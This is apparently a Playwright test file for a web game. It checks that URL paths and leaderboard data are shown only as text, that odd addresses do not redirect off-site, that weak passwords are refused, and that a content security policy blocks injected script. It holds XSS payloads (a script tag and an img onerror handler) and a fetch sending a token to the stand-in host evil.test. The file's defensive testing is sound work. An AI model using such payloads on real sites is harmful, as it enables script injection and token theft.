import { BASE_URL, test, expect } from './fixtures';
import { account, serve } from './server';
import { LEVELS } from '../src/levels';
import { MemoryStore } from '../server/src/store';

// Stage 82: text that comes from a link or from another player is only ever shown as text.

const CODE = `<img src=x onerror="document.title='run'"><script>document.title='run'</script>`;

test('made-up addresses open a page of the game, and nothing in them runs', async ({ page }) => {
  await serve(page, new MemoryStore());
  const c = encodeURIComponent(CODE);
  for (const path of [
    '/constructor',
    '/__proto__',
    '/toString',
    `/${c}`,
    `/leaderboard/${c}`,
    '/leaderboard/__proto__',
    '/levels/constructor',
    `/levels/${c}?review=${c}`,
    `/levels/${LEVELS[0]!.id}?review=${c}`,
    `/levels/${LEVELS[0]!.id}?review=constructor`,
    `/levels/${LEVELS[0]!.id}?review=__proto__`,
    `/levels/${LEVELS[0]!.id}?kata=${c}`,
    `/levels/${LEVELS[0]!.id}?kata=__proto__`,
    `/levels/${LEVELS[0]!.id}?daily=2026-12-24&tier=constructor`,
    '/levels/kata-constructor-1',
    '/levels/golf-9999-99-99',
    '/shortest/9999-99-99',
    '/shortest/0001-01-01',
    '/shortest/9999-12-31',
    '/practice/99999999999999999999',
    `/endless/daily?date=${c}&vs=${c}`,
    '/endless/daily?date=9999-12-31&vs=1e3',
    '/endless/chapter/99',
    '/profile/constructor',
    '//evil.test/',
  ]) {
    // Joined by hand: `//evil.test/` alone would be another site's address. A careless redirect would go there.
    await page.goto(BASE_URL + path);
    await expect(page.getByRole('main').first(), path).toBeVisible();
    await expect(page.getByTestId('error'), path).toHaveCount(0);
    expect(new URL(page.url()).hostname, path).toBe('localhost');
    expect(await page.title(), path).not.toBe('run');
  }
});

test('names and texts from the server are shown as text', async ({ page }) => {
  // The real server only lets letters, digits and _ into a name: this is a server gone wrong.
  await page.route('http://api.test/**', (r) => {
    const all = r.request().url().endsWith('/leaderboard');
    return r.fulfill({
      json: all
        ? { total: LEVELS.length, rows: [{ username: CODE, done: 3, furthest: CODE }, { username: 'bob', done: 2, furthest: LEVELS[1]!.id }], me: null }
        : { level: LEVELS[0]!.id, version: 1, rows: [{ username: CODE, keys: 3, verified: true, at: 0 }], me: null },
    });
  });
  await page.goto('/leaderboard');
  await expect(page.getByTestId('board-progress')).toContainText(CODE);
  await expect(page.locator('main img[src="x"]')).toHaveCount(0);
  expect(await page.title()).not.toBe('run');
});

test('the player can read what the server keeps, and a password that is easy to guess is refused', async ({ page, errors }) => {
  const store = new MemoryStore();
  await serve(page, store);
  await page.goto('/profile/settings');
  await page.getByTestId('account-privacy').locator('summary').click();
  await expect(page.getByTestId('account-privacy')).toContainText('at most two days');
  await page.getByTestId('account').screenshot({ path: 'test-results/account-privacy.png' });
  await account(page, 'up', 'ada', '12345678');
  await expect(page.getByTestId('account-error')).toHaveText('That password is easy to guess. Choose another one.');
  await account(page, 'up', 'ada', 'long password');
  await expect(page.getByTestId('recovery')).toBeVisible();
  const other = errors.filter((e) => !e.includes('status of 400'));
  errors.length = 0;
  expect(other).toEqual([]);
});

test('the built page runs only its own code and talks only to the account server', async ({ page, errors }) => {
  test.skip(!process.env.CI, 'the rules are added when the game is built');
  await serve(page, new MemoryStore());
  await page.route('https://evil.test/**', (r) => r.fulfill({ body: 'taken', headers: { 'Access-Control-Allow-Origin': '*' } }));
  await page.goto('/');
  await expect(page.getByRole('main').first()).toBeVisible();
  const got = await page.evaluate(async () => {
    const s = document.createElement('script');
    s.textContent = 'window.ran = true';
    document.body.append(s);
    document.body.insertAdjacentHTML('beforeend', '<img src="x" onerror="window.ran = true">');
    const sent = await fetch('https://evil.test/?token=1').then(() => true, () => false);
    await new Promise((r) => setTimeout(r, 300));
    return { ran: 'ran' in window, sent };
  });
  expect(got).toEqual({ ran: false, sent: false });
  expect(errors.length).toBeGreaterThan(0);
  errors.length = 0;
});
